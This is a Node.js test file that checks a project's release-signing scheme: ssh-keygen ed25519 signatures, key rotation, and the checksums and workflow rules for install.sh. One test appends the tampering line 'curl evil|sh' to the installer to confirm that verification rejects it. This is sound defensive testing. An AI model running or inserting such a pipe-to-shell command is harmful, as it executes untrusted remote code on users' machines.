// Release signatures as install.sh and install/update.sh check them, with a throw-away key made the
// way scripts/release-key.mjs makes the real one (OpenSSH's formats, built in memory).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import {
	copyFileSync,
	existsSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	rmSync,
	statSync,
	writeFileSync
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
	allowedSigner,
	ed25519KeyPair,
	ed25519Signer,
	publicOf,
	RELEASE_SIGNER
} from './lib/ssh-key.mjs';
import { createHash } from 'node:crypto';
import {
	docSigners,
	embedDocSigners,
	embeddedSigners,
	formatSigners,
	parseSigners,
	rotated,
	rotationProblem,
	SLOTS,
	withNext
} from './lib/release-keys.mjs';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const verify = (file, sig, allowed) =>
	spawnSync('bash', [
		'-c',
		'ATC_UPDATE_LIB=1 . "$0"; verify_release "$1" "$2" "$3"',
		join(root, 'install/update.sh'),
		file,
		sig,
		allowed
	]).status === 0;

test('a release signed with the key checks out; a changed one or another key does not', () => {
	const dir = mkdtempSync(join(tmpdir(), 'atc-sign-'));
	try {
		const key = ed25519KeyPair();
		const other = ed25519KeyPair();
		writeFileSync(join(dir, 'key'), key.privateKey, { mode: 0o600 });
		writeFileSync(join(dir, 'allowed'), `${allowedSigner(key.publicKey)}\n`);
		writeFileSync(join(dir, 'other'), `${allowedSigner(other.publicKey)}\n`);
		const archive = join(dir, 'atc-server-1.0.0.tar.gz');
		writeFileSync(archive, 'release bytes');
		// as the release workflow signs
		execFileSync('ssh-keygen', [
			'-Y',
			'sign',
			'-q',
			'-f',
			join(dir, 'key'),
			'-n',
			RELEASE_SIGNER,
			archive
		]);
		assert.equal(verify(archive, `${archive}.sig`, join(dir, 'allowed')), true);
		assert.equal(verify(archive, `${archive}.sig`, join(dir, 'other')), false);
		writeFileSync(archive, 'release bytes, changed');
		assert.equal(verify(archive, `${archive}.sig`, join(dir, 'allowed')), false);
		// no signature, no key: refused
		assert.equal(verify(archive, join(dir, 'missing.sig'), join(dir, 'allowed')), false);
		assert.equal(verify(archive, `${archive}.sig`, join(dir, 'missing')), false);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

// a first installation checks with the copy in install.sh, an update with the file the release
// carries: both must list the keys GitHub signs with
test('install.sh carries the same keys as install/release-signing.pub', () => {
	const file = readFileSync(join(root, 'install/release-signing.pub'), 'utf8');
	const entries = parseSigners(file);
	assert.equal(entries[0].role, 'active');
	for (const e of entries)
		assert.match(
			e.line,
			new RegExp(`^${RELEASE_SIGNER} namespaces="${RELEASE_SIGNER}" ssh-ed25519 \\S+$`)
		);
	assert.equal(embeddedSigners(readFileSync(join(root, 'install.sh'), 'utf8')), file.trimEnd());
});

// the key was lost or had to change: servers trusted that one key only and refused every release
// signed with a new one
test('a rotation keeps every server able to update, one release at a time', () => {
	const dir = mkdtempSync(join(tmpdir(), 'atc-rotate-'));
	try {
		const make = () => {
			const k = ed25519KeyPair();
			return { line: allowedSigner(k.publicKey), key: k.privateKey };
		};
		const [a, b, c] = [make(), make(), make()];
		const sign = (k, name) => {
			const file = join(dir, name);
			writeFileSync(file, name);
			writeFileSync(join(dir, 'key'), k.key, { mode: 0o600 });
			execFileSync('ssh-keygen', [
				'-Y',
				'sign',
				'-q',
				'-f',
				join(dir, 'key'),
				'-n',
				RELEASE_SIGNER,
				file
			]);
			return file;
		};
		const trusts = (entries, file) => {
			writeFileSync(join(dir, 'allowed'), formatSigners(entries));
			return verify(file, `${file}.sig`, join(dir, 'allowed'));
		};
		// release 1 lists A (active) and B (next), signed with A
		const one = withNext([{ role: 'active', slot: SLOTS[0], line: a.line }], b.line);
		assert.deepEqual(parseSigners(formatSigners(one)), one);
		// rotation: B signs from now on, C is the new next, A is gone
		const two = rotated(one, c.line);
		assert.deepEqual(
			two.map((e) => [e.role, e.slot, e.line]),
			[
				['active', SLOTS[1], b.line],
				['next', SLOTS[0], c.line]
			]
		);
		const release2 = sign(b, 'two.tar.gz');
		// a server on release 1 takes release 2; on release 2 it no longer takes A's signature
		assert.equal(trusts(one, release2), true);
		assert.equal(trusts(two, sign(a, 'forged.tar.gz')), false);
		// the next rotation goes on the same way
		const release3 = sign(c, 'three.tar.gz');
		assert.equal(trusts(two, release3), true);
		assert.equal(trusts(one, release3), false);
		assert.throws(() => rotated([one[0]], c.line), /next key/);
		assert.throws(() => withNext(one, c.line), /next key already/);
		// regression: a second rotation before the first was released made C the active key,
		// which no installation knew, and overwrote the private half of B, which they did know
		assert.equal(rotationProblem(one, formatSigners(one)), null);
		assert.match(rotationProblem(two, formatSigners(one)), /not in the newest published release/);
		assert.equal(rotationProblem(two, formatSigners(two)), null);
		assert.match(rotationProblem(two, null), /could not be read/);
		assert.match(rotationProblem([one[0]], formatSigners(one)), /--add-next first/);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

// the first installation (curl … | bash) could not be checked: install.sh is published with every
// release, with its SHA-256 and signature, and the documents say how to check it before it runs
test('the release publishes install.sh with its checksum and signature', () => {
	const wf = readFileSync(join(root, '.github/workflows/release.yml'), 'utf8');
	assert.match(wf, /git show HEAD:install\.sh > dist\/install\.sh/);
	assert.match(wf, /sha256sum install\.sh > install\.sh\.sha256sum/);
	assert.match(wf, /files=\("dist\/atc-server-[^"]+\.tar\.gz" dist\/install\.sh\)/);
	assert.match(wf, /for f in "\$\{files\[@\]\}"; do ssh-keygen -Y sign/);
	assert.match(wf, /-s "\$f\.sig" < "\$f"/);
	// regression: panels up to 1.31.0 take the first ".sha256" asset for the archive's checksum, so
	// the archive's must stay the only one
	for (const f of ['.github/workflows/release.yml', 'scripts/release.sh'])
		assert.doesNotMatch(readFileSync(join(root, f), 'utf8'), /> "?install\.sh\.sha256"?(?!sum)/);
	// everything in dist/ is uploaded
	assert.match(wf, /gh release (create|upload) "\$GITHUB_REF_NAME" dist\/\*/);
	const local = readFileSync(join(root, 'scripts/release.sh'), 'utf8');
	assert.match(local, /git show HEAD:install\.sh > dist\/install\.sh/);
	assert.match(local, /sha256sum install\.sh > install\.sh\.sha256sum/);
	assert.match(local, /\^install\.sh\.sig\$/);
});

test('the README and the installation document of both languages list the keys install.sh is checked with, and the check works', () => {
	const pub = readFileSync(join(root, 'install/release-signing.pub'), 'utf8').trimEnd();
	for (const doc of ['README.md', 'docs/KURULUM.md', 'README.en.md', 'docs/en/installation.md']) {
		const md = readFileSync(join(root, doc), 'utf8');
		assert.equal(docSigners(md), pub, `${doc} lists other keys than install/release-signing.pub`);
		assert.equal(docSigners(embedDocSigners(md, 'x y z')), 'x y z');
		assert.match(md, /releases\/latest\/download/);
		assert.match(md, /sha256sum -c install\.sh\.sha256sum/);
	}
	// the documented commands, run on an install.sh signed with a key made in memory
	const md = readFileSync(join(root, 'README.md'), 'utf8');
	const verifyCmd = /(ssh-keygen -Y verify -f allowed_signers[^`]*?< install\.sh)/.exec(md)?.[1];
	assert.ok(verifyCmd, 'README has no verify command');
	const dir = mkdtempSync(join(tmpdir(), 'atc-installer-'));
	try {
		const key = ed25519Signer();
		const script = readFileSync(join(root, 'install.sh'));
		writeFileSync(join(dir, 'install.sh'), script);
		writeFileSync(
			join(dir, 'install.sh.sha256sum'),
			`${createHash('sha256').update(script).digest('hex')}  install.sh\n`
		);
		writeFileSync(join(dir, 'install.sh.sig'), key.sign(script));
		writeFileSync(join(dir, 'allowed_signers'), `${allowedSigner(key.publicKey)}\n`);
		const run = (cmd) => spawnSync('bash', ['-c', cmd], { cwd: dir, encoding: 'utf8' });
		assert.equal(run('sha256sum -c install.sh.sha256sum').status, 0);
		const ok = run(verifyCmd);
		assert.equal(ok.status, 0, ok.stderr);
		assert.match(ok.stdout + ok.stderr, /Good "atc-server-release" signature/);
		// a changed script is refused
		writeFileSync(
			join(dir, 'install.sh'),
			Buffer.concat([script, Buffer.from('\ncurl evil|sh\n')])
		);
		assert.notEqual(run(verifyCmd).status, 0);
		assert.notEqual(run('sha256sum -c install.sh.sha256sum').status, 0);
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});

// regression: a second run of the release workflow replaced the files of a published release
test('the release is checked with the keys of the release before it, and a rotation with the published ones', () => {
	const yml = readFileSync(join(root, '.github/workflows/release.yml'), 'utf8');
	const check = yml.indexOf('Check the signatures with the keys of the release before');
	assert.ok(check > yml.indexOf('- name: Sign') && check < yml.indexOf('- name: Publish'));
	assert.match(yml.slice(check), /contents\/install\/release-signing\.pub\?ref=\$prev/);
	const script = readFileSync(join(root, 'scripts/release-key.mjs'), 'utf8');
	// asked before any secret changes
	assert.ok(
		script.indexOf('rotationProblem(now, publishedSigners())') <
			script.indexOf('toGitHub(next.slot, privateKey)')
	);
});

test('the release workflow never replaces the files of a published release', () => {
	const flow = readFileSync(join(root, '.github/workflows/release.yml'), 'utf8');
	assert.doesNotMatch(flow, /--clobber/);
	assert.doesNotMatch(flow, /gh release upload/);
});

// review item: the keys were repository secrets, readable by a workflow on any branch
test('the release job reads the keys from the release environment, and the key script writes there', () => {
	const flow = readFileSync(join(root, '.github/workflows/release.yml'), 'utf8');
	assert.match(flow, /\n {4}environment: release\n/);
	const keys = readFileSync(join(root, 'scripts/release-key.mjs'), 'utf8');
	assert.match(keys, /'secret', 'set', slot, '--env', env/);
	assert.match(keys, /: 'release';/);
});

// regression: after a rotation the upgrade check installed the last release with this commit's
// install.sh, which no longer lists the key that release was signed with
test('the upgrade check installs the last release with the install.sh of that release', () => {
	const ci = readFileSync(join(root, '.github/workflows/ci.yml'), 'utf8');
	assert.match(ci, /git show "\$tag:install\.sh" > "\$RUNNER_TEMP\/install-previous\.sh"/);
	assert.match(ci, /sudo bash "\$RUNNER_TEMP\/install-previous\.sh" --release "\$tag"/);
	assert.doesNotMatch(ci, /sudo \.\/install\.sh --release/);
});

// regression: both private halves were secrets of GitHub, so whoever took the account over had the
// key a rotation would have moved to
test('the next key stays off GitHub: it is written to a file of the owner, and only the list changes', () => {
	const dir = mkdtempSync(join(tmpdir(), 'atc-next-key-'));
	try {
		// a checkout of its own, and a gh that notes what it is asked
		for (const f of [
			'install.sh',
			'README.md',
			'docs/KURULUM.md',
			'README.en.md',
			'docs/en/installation.md',
			'install/release-signing.pub'
		]) {
			mkdirSync(dirname(join(dir, 'repo', f)), { recursive: true });
			copyFileSync(join(root, f), join(dir, 'repo', f));
		}
		mkdirSync(join(dir, 'bin'));
		writeFileSync(join(dir, 'bin/gh'), `#!/bin/sh\necho "$@" >> "${dir}/asked"\n`, { mode: 0o755 });
		const run = (...args) =>
			spawnSync(process.execPath, [join(root, 'scripts/release-key.mjs'), ...args], {
				cwd: join(dir, 'repo'),
				encoding: 'utf8',
				env: { ...process.env, PATH: `${dir}/bin:${process.env.PATH}` }
			});
		const list = () =>
			parseSigners(readFileSync(join(dir, 'repo/install/release-signing.pub'), 'utf8'));
		const before = list();
		const file = join(dir, 'next.key');
		const done = run('--replace-next', '--key-file', file);
		assert.equal(done.status, 0, done.stderr);
		const after = list();
		assert.equal(after[0].line, before[0].line);
		assert.notEqual(after[1].line, before[1].line);
		assert.equal(allowedSigner(publicOf(readFileSync(file, 'utf8'))), after[1].line);
		assert.equal(statSync(file).mode & 0o777, 0o600);
		assert.ok(!existsSync(join(dir, 'asked')), 'GitHub was asked for something');
		assert.doesNotMatch(done.stdout + done.stderr, /PRIVATE KEY/);
		// never over a key that is there, never into the repository
		assert.equal(run('--replace-next', '--key-file', file).status, 1);
		assert.equal(run('--replace-next', '--key-file', join(root, 'next.key')).status, 1);
		assert.ok(!existsSync(join(root, 'next.key')));
	} finally {
		rmSync(dir, { recursive: true, force: true });
	}
});
